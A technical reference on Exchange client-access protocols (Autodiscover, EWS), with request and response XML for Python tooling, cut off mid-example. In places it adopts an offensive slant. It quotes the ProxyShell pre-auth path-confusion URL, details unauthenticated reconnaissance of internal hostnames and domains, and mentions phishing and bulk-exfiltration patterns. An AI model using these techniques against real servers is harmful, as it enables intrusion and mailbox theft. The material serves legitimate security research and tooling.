# Microsoft Exchange Client-Access Protocols — Implementation Reference

Reference for building Python tooling against on-premises Exchange CAS (`Client Access` role,
Exchange 2013/2016/2019/SE; 2007/2010 noted where behaviour differs).

**Evidence legend** — every non-obvious claim is tagged:

| Tag | Meaning |
|---|---|
| `[V]` | Verified against a Microsoft Open Specification (MS-OX*/MS-AS*) or Microsoft Learn page |
| `[S]` | Verified against published tool source (exchangelib, ruler, MailSniper, Metasploit Exchange modules, owaManage) |
| `[O]` | Observed/field-reported behaviour, consistent across multiple independent sources but not spec'd |
| `[?]` | Not publicly documented; hypothesis or single-source. **Verify against the target before relying on it.** |

Primary specs used: `[MS-OXDSCLI]` v20250819, `[MS-OXDISCO]` v20250520, `[MS-OXWSADISC]` v20250520,
`[MS-OXWSCORE]` v20250520, `[MS-OXWSFOLD]`, `[MS-OXWSMSG]`, `[MS-OXWSATT]`, `[MS-OXWSMTGS]`,
`[MS-OXWSSYNC]`, `[MS-OXCMAPIHTTP]` v20250520, `[MS-ASHTTP]` v20250520, `[MS-ASWBXML]` v20250520.
Exchange docs mirror: `officeprotocoldoc.z19.web.core.windows.net/files/<SPEC>/[<SPEC>].pdf`.

---

## 0. Surface map (single-table orientation)

| Path | Protocol | Auth | Method |
|---|---|---|---|
| `/autodiscover/autodiscover.xml` | POX Autodiscover | Basic/NTLM/Kerberos, or **none** (redirect leak) | POST (GET tolerated) |
| `/autodiscover/autodiscover.svc` | SOAP Autodiscover | as above | POST |
| `/autodiscover/autodiscover.json` | JSON Autodiscover v2 | as above (or none on EXO) | GET |
| `/autodiscover/autodiscover.json/v1.0/<email>` | JSON Autodiscover v2 path form `[?]` | as above | GET |
| `/EWS/Exchange.asmx` | EWS (SOAP 1.1) | Basic / NTLM / Negotiate (Kerberos) / OAuth bearer | POST |
| `/EWS/Services.wsdl`, `/EWS/messages.xsd`, `/EWS/types.xsd` | EWS schema | anonymous or auth | GET |
| `/owa/` | OWA | forms auth (`/owa/auth.owa`) or Windows | GET |
| `/owa/auth/logon.aspx` | OWA logon page | anonymous | GET |
| `/owa/auth.owa` | OWA forms logon target | anonymous → sets cookies | POST |
| `/owa/service.svc` | OWA JS service (JSON) | `cadata` cookie + `X-OWA-CANARY` | POST/GET |
| `/owa/service.svc/s/<Action>` | OWA JSON "session" endpoints (incl. GetFileAttachment) | as above | GET |
| `/ecp/` | ECP (admin UI) | forms/Windows cookie | GET |
| `/ecp/DDI/DDIService.svc/<Method>?schema=<Schema>` | ECP DDI (JSON cmdlet proxy) | `ASP.NET_SessionId` + `msExchEcpCanary` | POST |
| `/ecp/DDI/DDI.asmx` | legacy ECP DDI (SOAP) `[?]` | as above | POST |
| `/ecp/proxyLogon.ecp` | ECP internal session-mint | header-supplied identity | POST |
| `/ecp/Current/exporttool/*.application` | ClickOnce manifest (build leak) | anonymous `[O]` | GET |
| `/Microsoft-Server-ActiveSync` | EAS (WBXML) | Basic / OAuth / client cert | POST/OPTIONS |
| `/mapi/emsmdb/?MailboxId=<addr>` | MAPI/HTTP mailbox | NTLM/Negotiate/OAuth | POST only |
| `/mapi/nspi/?MailboxId=<addr>` | MAPI/HTTP address book | as above | POST only |
| `/rpc/rpcproxy.dll?<fqdn>:6001` | RPC/HTTP (mailbox, EMSMDB) | NTLM / Negotiate | POST, `RPC_IN_DATA`, `RPC_OUT_DATA` |
| `/rpc/rpcproxy.dll?<fqdn>:6004` | RPC/HTTP (directory, NSPI) | as above | as above |
| `/PowerShell/` | Exchange remote PowerShell (WSMan/PSRP) | Kerberos (Negotiate) / Basic | POST |

IIS path matching is **case-insensitive** throughout: `/ews/exchange.asmx` ≡ `/EWS/Exchange.asmx`,
`/Autodiscover/Autodiscover.xml` ≡ `/autodiscover/autodiscover.xml`. `[V]` (IIS semantics)

---

## 1. Autodiscover

### 1.1 Endpoints and request shapes

**POX (Exchange 2007+) — `[V]` MS-OXDSCLI §2.2.3, MS-OXDISCO §3.1.5.2**

```
POST /autodiscover/autodiscover.xml HTTP/1.1
Content-Type: text/xml; charset=utf-8
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006">
  <Request>
    <EMailAddress>user@contoso.com</EMailAddress>
    <AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema>
  </Request>
</Autodiscover>
```

`<Request>` children (exactly one identity + one schema) — `[V]` MS-OXDSCLI §2.2.3.1.1:
`<EMailAddress>` (`EmailAddress (NonEmptyStringType)`) **or** `<LegacyDN>` (`/o=Contoso/ou=Exchange
Administrative Group (FYDIBOHF23SPDLT)/cn=Recipients/cn=<hex>`), plus `<AcceptableResponseSchema>`.

`AcceptableResponseSchema` values:

| Value | Returns |
|---|---|
| `http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a` | Outlook providers (`EXCH`, `EXPR`, `EXHTTP`, `WEB`, `mapiHttp`) — the one you want |
| `http://schemas.microsoft.com/exchange/autodiscover/mobilesync/responseschema/2006` | `MobileSync` provider (`ASUrl`) — EAS |
| `http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006` | legacy 2006 schema |

Request root namespace mirrors the client: `.../autodiscover/outlook/requestschema/2006` for Outlook,
`.../autodiscover/mobilesync/requestschema/2006` for EAS `[S]` (peas `eas_client/autodiscovery.py`).

**SOAP Autodiscover (Exchange 2010+) — `[V]` MS-OXWSADISC §1.5**

```
POST https://<host>/autodiscover/autodiscover.svc
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://schemas.microsoft.com/exchange/2010/Autodiscover/Autodiscover/GetUserSettings"
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:a="http://schemas.microsoft.com/exchange/2010/Autodiscover"
               xmlns:wsa="http://www.w3.org/2005/08/addressing">
  <soap:Header>
    <a:RequestedServerVersion>Exchange2010</a:RequestedServerVersion>
    <wsa:Action>http://schemas.microsoft.com/exchange/2010/Autodiscover/Autodiscover/GetUserSettings</wsa:Action>
    <wsa:To>https://autodiscover.contoso.com/autodiscover/autodiscover.svc</wsa:To>
  </soap:Header>
  <soap:Body>
    <a:GetUserSettingsRequestMessage xmlns:a="http://schemas.microsoft.com/exchange/2010/Autodiscover">
      <a:Request>
        <a:Users><a:User><a:Mailbox>user@contoso.com</a:Mailbox></a:User></a:Users>
        <a:RequestedSettings>
          <a:Setting>InternalEwsUrl</a:Setting><a:Setting>ExternalEwsUrl</a:Setting>
          <a:Setting>InternalMailboxServer</a:Setting><a:Setting>ExternalMailboxServer</a:Setting>
          <a:Setting>MailboxDN</a:Setting><a:Setting>ActiveDirectoryServer</a:Setting>
          <a:Setting>ExternalOABUrl</a:Setting><a:Setting>InternalOABUrl</a:Setting>
          <a:Setting>EcpUrl</a:Setting><a:Setting>EwsSupportedSchemas</a:Setting>
        </a:RequestedSettings>
      </a:Request>
    </a:GetUserSettingsRequestMessage>
  </soap:Body>
</soap:Envelope>
```

The `autodiscover.svc` path is the only SOAP path named by `[MS-OXWSADISC]` (U1/U2). The alternate
spelling `/Autodiscover/AutodiscoverService.svc` (and `/Autodiscover/AutodiscoverService.svc/root`)
appears in some client code and WCF service metadata; **not** in the spec — treat as `[?]` and probe
both if the documented path 404s.

**JSON v2 (Exchange 2016+/EXO) — `[O]` (not publicly documented by Microsoft)**

```
GET /autodiscover/autodiscover.json?Email=user@contoso.com&Protocol=ActiveSync&RedirectCount=1
```

Real client request seen in the wild `[O]`
(`User-Agent: Android-Mail/2022.08.07...`, HTTP/1.0):

```
GET /autodiscover/autodiscover.json?Email=ronny.forberger%40forberger-online.de&Protocol=ActiveSync&RedirectCount=1 HTTP/1.0
```

Path form used by EXO (`[?]` on-prem): `GET /autodiscover/autodiscover.json/v1.0/<email>?Protocol=EWS`.

Query parameters: `Email` (URL-encoded SMTP), `Protocol` (`ActiveSync`, `EWS`, `AutodiscoverV1`,
`MAPI`? `[?]`), `RedirectCount` (integer redirect counter, `[O]`).

Response `[O]`:

```json
{"Protocol":"ActiveSync","Url":"https://mail.contoso.com/Microsoft-Server-ActiveSync"}
{"Protocol":"EWS","Url":"https://mail.contoso.com/EWS/Exchange.asmx"}
{"Protocol":"AutodiscoverV1","Url":"https://mail.contoso.com/autodiscover/autodiscover.xml"}
```

Unknowns, all `[?]`: exact casing rules for `Protocol` (one independent implementation had to
lower-case the value to match), whether repeated `Protocol=` params yield a JSON array, and error
shapes (`{"ErrorCode":...}` vs HTTP 400). Probe and record, do not assume.

> Offensive note that matters for path-confusion work: Exchange's front end decides "this is an
> Autodiscover v2 request" with `path.EndsWith("/autodiscover.json", OrdinalIgnoreCase)` and then
> takes the mailbox from the **`Email` query parameter** (`EwsAutodiscoverProxyRequestHandler.
> ResolveAnchorMailbox`). That is why `…/autodiscover.json?@foo.com/?&Email=autodiscover/
> autodiscover.json%3f@foo.com` is the canonical ProxyShell pre-auth path — the explicit-logon
> token is stripped from the URL, leaving `/` on the backend. `[O]` (Orange Tsai, ProxyShell)

### 1.2 Response fields (POX) that leak internal topology

Root: `<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/responseschema/2006">`
→ `<Response xmlns=".../outlook/responseschema/2006a">`. `[V]` MS-OXDSCLI §2.2.4

```xml
<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/responseschema/2006">
 <Response xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a">
  <User>
   <DisplayName>User One</DisplayName>
   <LegacyDN>/o=Contoso/ou=Exchange Administrative Group (FYDIBOHF23SPDLT)/cn=Recipients/cn=1a2b3c</LegacyDN>
   <DeploymentId>0f4b1c8e-...</DeploymentId>
   <AutoDiscoverSMTPAddress>user@contoso.com</AutoDiscoverSMTPAddress>
  </User>
  <Account>
   <AccountType>email</AccountType>
   <Action>settings</Action>          <!-- or redirectAddr / redirectUrl -->
   <MicrosoftOnline>False</MicrosoftOnline>
   <Protocol Type="EXHTTP" Version="1">
     <Server>mail.contoso.com</Server>
     <ServerDN>/o=Contoso/ou=Exchange Administrative Group (FYDIBOHF23SPDLT)/cn=Configuration/cn=Servers/cn=MBX01</ServerDN>
     <ServerVersion>15.1.2507.6</ServerVersion>
     <MdbDN>/o=Contoso/.../cn=Databases/cn=Mailbox Database 01</MdbDN>
     <PublicFolderServer>mail.contoso.com</PublicFolderServer>
     <SSL>On</SSL>
     <AuthPackage>Ntlm</AuthPackage>
     <EwsUrl>https://mail.contoso.com/EWS/Exchange.asmx</EwsUrl>
     <EcpUrl>https://mail.contoso.com/ecp/</EcpUrl>
     <EcpUrl-um>https://mail.contoso.com/ecp/?rfr=owa&amp;p=customize/voicemail.aspx&amp;exsvurl=1</EcpUrl-um>
     <OABUrl>https://mail.contoso.com/OAB/...</OABUrl>
     <MailStore>
       <InternalUrl>https://mbx01.contoso.com/mapi/emsmdb/?MailboxId=9c8f...@contoso.com</InternalUrl>
       <ExternalUrl>https://mail.contoso.com/mapi/emsmdb/?MailboxId=9c8f...@contoso.com</ExternalUrl>
     </MailStore>
     <AddressBook>
       <InternalUrl>https://mbx01.contoso.com/mapi/nspi/?MailboxId=9c8f...@contoso.com</InternalUrl>
       <ExternalUrl>https://mail.contoso.com/mapi/nspi/?MailboxId=9c8f...@contoso.com</ExternalUrl>
     </AddressBook>
     <Internal><OWAUrl AuthenticationMethod="Fba,WindowsIntegrated">https://mail.contoso.com/owa/</OWAUrl></Internal>
     <External><OWAUrl AuthenticationMethod="Fba">https://mail.contoso.com/owa/</OWAUrl></External>
   </Protocol>
   <Protocol Type="EXCH"> <Server>mbx01.contoso.com</Server> <ServerDN>...</ServerDN> ... </Protocol>
   <Protocol Type="WEB"> <Internal><OWAUrl>...</OWAUrl></Internal> <External>...</External> </Protocol>
  </Account>
 </Response>
</Autodiscover>
```

`Protocol/@Type` values and what each reveals `[V]`/`[O]`:

| Type | Meaning | Interesting children |
|---|---|---|
| `EXCH` | Exchange 2007/2010 **internal** MAPI/RPC | `Server` (mailbox FQDN), `ServerDN`, `ServerVersion`, `MdbDN`, `Port=6001` |
| `EXPR` | Exchange 2007/2010 **external** (RPC/HTTP) | `Server`, `SSL`, `AuthPackage`, `CertPrincipalName` |
| `EXHTTP` | Exchange 2013+ Outlook Anywhere / MAPI/HTTP | `EwsUrl`, `EcpUrl`, `OABUrl`, `MailStore/*`, `AddressBook/*`, `ServerVersion` |
| `WEB` | OWA | `Internal/OWAUrl`, `External/OWAUrl`, `AuthenticationMethod` |
| `mapiHttp` | MAPI/HTTP (only if `X-MapiHttpCapability` sent) | attribute `Version`, children `MailStore`, `AddressBook` `[V]` MS-OXDSCLI §2.2.4.1.1.2.6 |

High-value leaks, in priority order for recon:

1. `User/LegacyDN` → full AD org/administrative-group/Exchange-legacy DN. Used as the `UserDn` in
   the MAPI/HTTP Connect body.
2. `Protocol/Server` + `ServerDN` and `MailStore/InternalUrl` → **internal hostnames** not otherwise
   resolvable from outside (split-brain DNS bypass).
3. `ServerVersion` / `ServerVersionInfo` → exact CU build (see §9).
4. `MdbDN` → mailbox database name (target-selection for DB-scoped attacks).
5. `Account/MicrosoftOnline=true` → hybrid/EXO tenant.
6. `Account/Action=redirectAddr` + `RedirectAddr` → target moved to another forest/tenant
   (ruler follows this and retries with the new address `[S]`).
7. `EcpUrl-*`, `OABUrl`, `UMUrl`, `SharingUrl` → additional vdirs, each with its own auth config.

`X-MapiHttpCapability` behaviour `[V]` MS-OXDSCLI §2.2.2.1 / §3.2.5.1: send
`X-MapiHttpCapability: 1` (integer > 0 = highest supported `Protocol` response-format version) and
`X-AnchorMailbox: <smtp>`; the server then emits `Protocol Type="mapiHttp" Version="1"`. Without the
header the MAPI/HTTP provider is omitted. `X-ClientCanHandle: Negotiate,ExHttpInfo` controls whether
`AuthPackage=negotiate` and `EXHTTP` providers appear `[V]` §2.2.2.3.

### 1.3 SCP lookup in AD (MS-OXDISCO)

`[V]` MS-OXDISCO §2.2.1.2 — LDAP search, `scope=LDAP_SCOPE_SUBTREE`, attrs
`serviceBindingInformation,Keywords`, filter:

```
(&(objectcategory=serviceConnectionPoint)(|(keywords=67661D7F-8FC4-4fa7-BFAC-E1D7794C1F68)(keywords=77378F46-2C66-4aa9-A6A6-3E7A48B19596)))
```

Keyword GUID semantics `[V]` §3.1.5.1:

| GUID | Meaning |
|---|---|
| `77378F46-2C66-4aa9-A6A6-3E7A48B19596` | *Autodiscover URI map* → `serviceBindingInformation` is an `http(s)://` URI of an Autodiscover endpoint |
| `67661D7F-8FC4-4fa7-BFAC-E1D7794C1F68` | *Autodiscover directory-service map* → `serviceBindingInformation` is an `LDAP://host[:port]` to re-query |

Extra `Keywords` extensions: `Domain=<authoritativeDomain>`, `Site=<ADSite>` `[V]` §3.2.3.1.

Real Exchange SCP object shape `[O]`:

```
CN=<GUID>,CN=Autodiscover,CN=Exchange Components,CN=<Organization>,CN=Microsoft Exchange,CN=Services,CN=Configuration,DC=contoso,DC=com
objectClass: serviceConnectionPoint
serviceBindingInformation: https://mail.contoso.com/Autodiscover/Autodiscover.xml
keywords: 77378F46-2C66-4aa9-A6A6-3E7A48B19596
keywords: Site=Default-First-Site-Name
keywords: Domain=contoso.com
```

Python: `ldap3` bind to `GC://<dc>:3268` or `LDAP://<dc>:389`, base
`CN=Configuration,DC=contoso,DC=com`. Requires any authenticated domain context (unauthenticated
LDAP SCP read fails on hardened forests). EWS Managed API exposes this as
`ExchangeService.EnableScpLookup` `[V]` (Microsoft blog, EWS impersonation/affinity).

DNS alternative `[V]` MS-OXDISCO §2.2.2: `SRV _autodiscover._tcp.<domain>`; pick highest
priority/weight record whose port is 443 (exchangelib does exactly this `[S]`).

### 1.4 Unauthenticated "autodiscover redirect" probing

`[V]` MS-OXWSADISC §1.5 **indirect attempt** and MS-OXDISCO §2.2.3/§3.1.5.2:

1. Unauthenticated request to the **non-TLS** endpoint:
   `POST http://autodiscover.<domain>/autodiscover/autodiscover.xml` (body: normal POX; `GET` also
   triggers the redirect `[S]` peas/ruler).
2. Server answers `HTTP/1.1 302` with `Location: https://<real-cas-host>/autodiscover/autodiscover.xml`.
3. Take the **host element** of that URL and build `https://<host>/autodiscover/autodiscover.svc`,
   then call `GetFederationInformation`/`GetUserSettings`.
4. Follow 302s only to `https://` URLs; cap redirect count (`RedirectCount` param in the JSON v2 flow).

Candidate list before any probing `[V]` MS-OXDISCO §3.1.5.2 + MS-OXWSADISC U1/U2:

```
http://<domain>/Autodiscover/Autodiscover.xml
https://Autodiscover.<domain>/Autodiscover/Autodiscover.xml
https://autodiscover.<domain>/autodiscover/autodiscover.svc
https://<domain>/autodiscover/autodiscover.svc
http://autodiscover.<domain>/autodiscover/autodiscover.xml      (redirect-probe only)
```

Why this matters operationally: the 302 fires **before** authentication, so an unauthenticated
external client learns the internal CAS/mailbox FQDN and the exact `/autodiscover/...` path layout,
plus whether the deployment is 2007/2010 (redirect to `/autodiscover/autodiscover.xml`) vs 2013+
(also serves `.svc`). No credentials, no logs beyond IIS.

Second no-auth leak, independent of Autodiscover `[S]`/`[O]`: `GET /owa/` or `/EWS/Exchange.asmx`
returns `401` with `WWW-Authenticate: Negotiate <base64 SPNEGO/NTLMSSP CHALLENGE>`. The NTLMSSP
`CHALLENGE_MESSAGE` carries `TargetName` (NetBIOS domain) and `TargetInfo` AV pairs including
`MsvAvNbDomainName`, `MsvAvDnsDomainName`, `MsvAvDnsComputerName`, `MsvAvDnsTreeName`,
`MsvAvTimestamp`. That is the basis of MailSniper's `Invoke-DomainHarvestOWA`
("enumerate the internal domain name based off of the WWW-Authenticate header response"). Parse with
`impacket.ntlm` / `pyspnego` rather than hand-rolling.

---

## 2. EWS — Exchange Web Services

### 2.1 Envelope and namespaces

```
POST /EWS/Exchange.asmx HTTP/1.1
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://schemas.microsoft.com/exchange/services/2006/messages/GetFolder"
```

Namespaces (memorise these three):

```xml
xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"                              <!-- SOAP 1.1 -->
xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"                 <!-- Types.xsd -->
xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages"              <!-- Messages.xsd -->
```

Canonical skeleton (works for every operation):

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"
               xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages">
  <soap:Header>
    <t:RequestServerVersion Version="Exchange2016"/>
    <!-- optional, order-insensitive in practice: -->
    <t:ExchangeImpersonation>
      <t:ConnectingSID><t:PrimarySmtpAddress>target@contoso.com</t:PrimarySmtpAddress></t:ConnectingSID>
    </t:ExchangeImpersonation>
    <t:MailboxCulture>en-US</t:MailboxCulture>
    <t:TimeZoneContext><t:TimeZoneDefinition Id="UTC"/></t:TimeZoneContext>
    <t:DateTimePrecision>Seconds</t:DateTimePrecision>
  </soap:Header>
  <soap:Body>
    <!-- operation element in the messages namespace -->
  </soap:Body>
</soap:Envelope>
```

> **SOAPAction is optional in practice.** Exchange routes on the SOAP body's root element.
> exchangelib — a widely deployed production client — sends only
> `Content-Type: text/xml; charset=utf-8` and `Accept-Encoding: gzip, deflate`, with **no SOAPAction
> at all** `[S]`. Sending the correct `SOAPAction` is still recommended (it is required by strict
> intermediaries and used by the .NET EWS Managed API), but omitting it is a valid fallback when a
> proxy mangles the header.

Response envelope carries `<t:ServerVersionInfo MajorVersion="15" MinorVersion="1"
MajorBuildNumber="2507" MinorBuildNumber="6" Version="Exchange2016"/>` in the SOAP header — a free
version oracle (`[V]`).

### 2.2 `RequestServerVersion` values

`[V]` Learn "RequestServerVersion" (enum tops out at `Exchange2013_SP1` in the 2015 doc set):

| Value | Server |
|---|---|
| `Exchange2007` | Exchange 2007 RTM |
| `Exchange2007_SP1` | Exchange 2007 SP1/SP2/SP3 |
| `Exchange2010` | Exchange 2010 RTM |
| `Exchange2010_SP1` | Exchange 2010 SP1 |
| `Exchange2010_SP2` | Exchange 2010 SP2/SP3 |
| `Exchange2013` | Exchange 2013 |
| `Exchange2013_SP1` | Exchange 2013 SP1+ (highest value in EWS Managed API's `ExchangeVersion` enum) |
| `Exchange2016` | Exchange 2016/2019/SE — accepted; `[V]`-adjacent: the shipped `Types.xsd`/`Messages.xsd` in `[MS-OXWSCORE]`/`[MS-OXWSMSG]` are labelled `version="Exchange2016"` |

Probing strategy used by exchangelib `[S]`: start at the lowest version that supports the operation
and walk upward on `ErrorInvalidServerVersion` / `ErrorInvalidSchemaVersionForMailboxVersion`.
`ErrorIncorrectSchemaVersion` means the element is not valid for that server version.

### 2.3 SOAPAction strings

Format, for every operation: `http://schemas.microsoft.com/exchange/services/2006/messages/<Operation>`
`[V]`-derived (default ASMX `SoapDocumentMethod` action = messages namespace + method name; matches
the WSDL served at `/EWS/Services.wsdl`).

| Operation | SOAPAction |
|---|---|
| GetFolder | `http://schemas.microsoft.com/exchange/services/2006/messages/GetFolder` |
| FindItem | `…/messages/FindItem` |
| GetItem | `…/messages/GetItem` |
| CreateItem | `…/messages/CreateItem` |
| UpdateItem | `…/messages/UpdateItem` |
| DeleteItem | `…/messages/DeleteItem` |
| SendItem | `…/messages/SendItem` |
| MoveItem | `…/messages/MoveItem` |
| CopyItem | `…/messages/CopyItem` |
| Subscribe | `…/messages/Subscribe` |
| GetEvents | `…/messages/GetEvents` |
| SyncFolderItems | `…/messages/SyncFolderItems` |
| ResolveNames | `…/messages/ResolveNames` |
| ExpandDL | `…/messages/ExpandDL` |
| FindPeople | `…/messages/FindPeople` |
| GetUserOofSettings | `…/messages/GetUserOofSettings` ⚠ body element is `<m:GetUserOofSettingsRequest>` |
| SetUserOofSettings | `…/messages/SetUserOofSettings` ⚠ body element is `<m:SetUserOofSettingsRequest>` |
| GetDelegate | `…/messages/GetDelegate` |
| AddDelegate | `…/messages/AddDelegate` |
| RemoveDelegate | `…/messages/RemoveDelegate` |
| GetMailTips | `…/messages/GetMailTips` |
| GetUserAvailability | `…/messages/GetUserAvailability` ⚠ body element is `<m:GetUserAvailabilityRequest>` |
| ConvertId | `…/messages/ConvertId` |
| CreateAttachment | `…/messages/CreateAttachment` |
| GetAttachment | `…/messages/GetAttachment` |
| GetRoomLists | `…/messages/GetRoomLists` |
| GetRooms | `…/messages/GetRooms` |
| FindConversation | `…/messages/FindConversation` |
| GetConversationItems | `…/messages/GetConversationItems` |
| ExportItems | `…/messages/ExportItems` |
| UploadItems | `…/messages/UploadItems` |
| (rules) UpdateInboxRules | `…/messages/UpdateInboxRules` |
| (rules) GetInboxRules | `…/messages/GetInboxRules` |

⚠ **Correction to a common assumption:** Inbox rules are **not** created by `CreateItem`. There is no
`Rules` element on `CreateItem`. Rules use `GetInboxRules` / `UpdateInboxRules`, whose
`<m:Operations>` block holds `<t:CreateRuleOperation>`, `<t:SetRuleOperation>`,
`<t:DeleteRuleOperation>` `[V]` Learn "UpdateInboxRules operation". See §2.5.16.

### 2.4 `DistinguishedFolderId` names

`[V]` Learn "DistinguishedFolderId" (`Id` attribute values):

```
calendar contacts deleteditems drafts inbox journal notes outbox sentitems tasks
msgfolderroot root junkemail searchfolders voicemail
recoverableitemsroot recoverableitemsdeletions recoverableitemsversions recoverableitemspurges
archiveroot archivemsgfolderroot archivedeleteditems archiveinbox
archiverecoverableitemsroot archiverecoverableitemsdeletions archiverecoverableitemsversions archiverecoverableitemspurges
syncissues conflicts localfailures serverfailures
recipientcache quickcontacts conversationhistory adminauditlogs
todosearch mycontacts directory imcontactlist peopleconnect favorites
```

`archiveinbox` requires build ≥ 15.00.0913.09. `<t:DistinguishedFolderId Id="inbox">` may also carry
`<t:Mailbox><t:EmailAddress>…</t:EmailAddress></t:Mailbox>` to address another mailbox without
impersonation `[V]`.

### 2.5 Minimal working bodies

All snippets are body-only; wrap in the §2.1 envelope. `m:` is used explicitly where the MS docs use
`xmlns=` defaults — both parse identically.

#### 2.5.1 GetFolder

`[V]` Learn "GetFolder operation" (verbatim shape):

```xml
<m:GetFolder>
  <m:FolderShape><t:BaseShape>Default</t:BaseShape></m:FolderShape>
  <m:FolderIds>
    <t:DistinguishedFolderId Id="inbox"/>
    <t:DistinguishedFolderId Id="msgfolderroot"/>
    <t:FolderId Id="AAMkAD...="/>
  </m:FolderIds>
</m:GetFolder>
```

`FolderShape/BaseShape` = `IdOnly` | `Default` | `AllProperties` `[V]`. Add
`<t:AdditionalProperties><t:FieldURI FieldURI="folder:DisplayName"/></t:AdditionalProperties>`
(also `folder:TotalCount`, `folder:ChildFolderCount`, `folder:UnreadCount`, `folder:ParentFolderId`).
Response: `m:ResponseMessages/m:GetFolderResponseMessage/m:Folders/t:Folder`.

#### 2.5.2 FindItem with restriction + paging

`[V]` Learn "FindItem operation" / "IndexedPageItemView". Element order inside `<m:FindItem>` matters
(XSD sequence): `ItemShape`, view, `GroupBy`, `Restriction`, `SortOrder`, `ParentFolderIds`.

```xml
<m:FindItem Traversal="Shallow">
  <m:ItemShape>
    <t:BaseShape>IdOnly</t:BaseShape>
    <t:AdditionalProperties>
      <t:FieldURI FieldURI="item:Subject"/>
      <t:FieldURI FieldURI="item:DateTimeReceived"/>
      <t:FieldURI FieldURI="message:From"/>
      <t:FieldURI FieldURI="item:HasAttachments"/>
    </t:AdditionalProperties>
  </m:ItemShape>
  <m:IndexedPageItemView MaxEntriesReturned="100" Offset="0" BasePoint="Beginning"/>
  <m:Restriction>
    <t:Contains ContainmentMode="Substring" ContainmentComparison="IgnoreCase">
      <t:FieldURI FieldURI="item:Subject"/>
      <t:Constant Value="invoice"/>
    </t:Contains>
  </m:Restriction>
  <m:SortOrder>
    <t:FieldOrder Order="Descending"><t:FieldURI FieldURI="item:DateTimeReceived"/></t:FieldOrder>
  </m:SortOrder>
  <m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds>
</m:FindItem>
```

`Traversal` = `Shallow` | `SoftDeleted` (required). Combining `SoftDeleted` with a restriction
returns zero items `[V]`. Restriction operators: `And`/`Or`/`Not`, `IsEqualTo`, `IsNotEqualTo`,
`IsGreaterThan`, `IsGreaterThanOrEqualTo`, `IsLessThan`, `IsLessThanOrEqualTo`, `Contains`,
`Excludes`, `Exists`; `FieldURIOrConstant` wraps either `<t:FieldURI .../>` or
`<t:Constant Value="..."/>`. `Contains` requires `ContainmentMode`
(`FullString`|`Prefixed`|`Substring`|`PrefixOnWords`|`ExactPhrase`) and `ContainmentComparison`
(`Exact`|`IgnoreCase`|`IgnoreNonSpacingCharacters`|`Loose`|`IgnoreCaseAndNonSpacingCharacters`|
`LooseAndIgnoreCase`|`LooseAndIgnoreNonSpace`|`LooseAndIgnoreCaseAndIgnoreNonSpace`). `[V]`

Response paging fields `[V]`: `m:RootFolder` carries `TotalItemsInView` and
`IncludesLastItemInRange`; keep requesting with `Offset += MaxEntriesReturned` until
`IncludesLastItemInRange="true"`. FindItem truncates streamable properties to **512 bytes** (255
UTF-16 chars) and never returns `Body`/`Attachments`/full recipient lists — use `GetItem` for those.
`[V]`

Alternative: AQS search with `<m:QueryString>from:boss subject:q1</m:QueryString>` (Exchange 2010+,
replaces `Restriction`), and `CalendarView` (`StartDate`/`EndDate`/`MaxEntriesReturned`) for calendar
expansion. `[V]`

#### 2.5.3 GetItem with MimeContent

```xml
<m:GetItem>
  <m:ItemShape>
    <t:BaseShape>IdOnly</t:BaseShape>
    <t:IncludeMimeContent>true</t:IncludeMimeContent>
    <t:BodyType>Best</t:BodyType>
  </m:ItemShape>
  <m:ItemIds>
    <t:ItemId Id="AAMkADQ1...="/>
  </m:ItemIds>
</m:GetItem>
```

Returns `<t:MimeContent CharacterSet="UTF-8">base64(RFC822)</t:MimeContent>` `[V]`. `BodyType` =
`Best` | `HTML` | `Text`; other shape switches: `FilterHtmlContent`, `ConvertHtmlCodePageToUTF8`,
`AdditionalProperties`. For bulk exfil prefer `ExportItems` (§2.5.28) — MIME loses MAPI properties.

#### 2.5.4 CreateItem — Message

```xml
<m:CreateItem MessageDisposition="SaveOnly">
  <m:Items>
    <t:Message>
      <t:Subject>Quarterly numbers</t:Subject>
      <t:Body BodyType="HTML">&lt;html&gt;&lt;body&gt;see attached&lt;/body&gt;&lt;/html&gt;</t:Body>
      <t:ToRecipients>
        <t:Mailbox><t:EmailAddress>victim@contoso.com</t:EmailAddress>
          <t:RoutingType>SMTP</t:RoutingType></t:Mailbox>
      </t:ToRecipients>
      <t:CcRecipients/>
      <t:BccRecipients/>
      <t:IsDeliveryReceiptRequested>false</t:IsDeliveryReceiptRequested>
    </t:Message>
  </m:Items>
</m:CreateItem>
```

`MessageDisposition` = `SaveOnly` | `SendOnly` | `SendAndSaveCopy` `[V]`. `SendOnly` **sends
immediately** without a separate `SendItem` call; `SaveOnly` + `<m:SendItem>` (or `SendAndSaveCopy`)
is the draft-then-send pattern used by phishing tooling.

#### 2.5.5 CreateItem — CalendarItem

```xml
<m:CreateItem SendMeetingInvitations="SendToNone">
  <m:Items>
    <t:CalendarItem>
      <t:Subject>Sync</t:Subject>
      <t:Start>2026-01-15T10:00:00Z</t:Start>
      <t:End>2026-01-15T11:00:00Z</t:End>
      <t:Location>Room 1</t:Location>
      <t:Body BodyType="Text">agenda</t:Body>
      <t:IsAllDayEvent>false</t:IsAllDayEvent>
      <t:LegacyFreeBusyStatus>Busy</t:LegacyFreeBusyStatus>
      <t:RequiredAttendees>
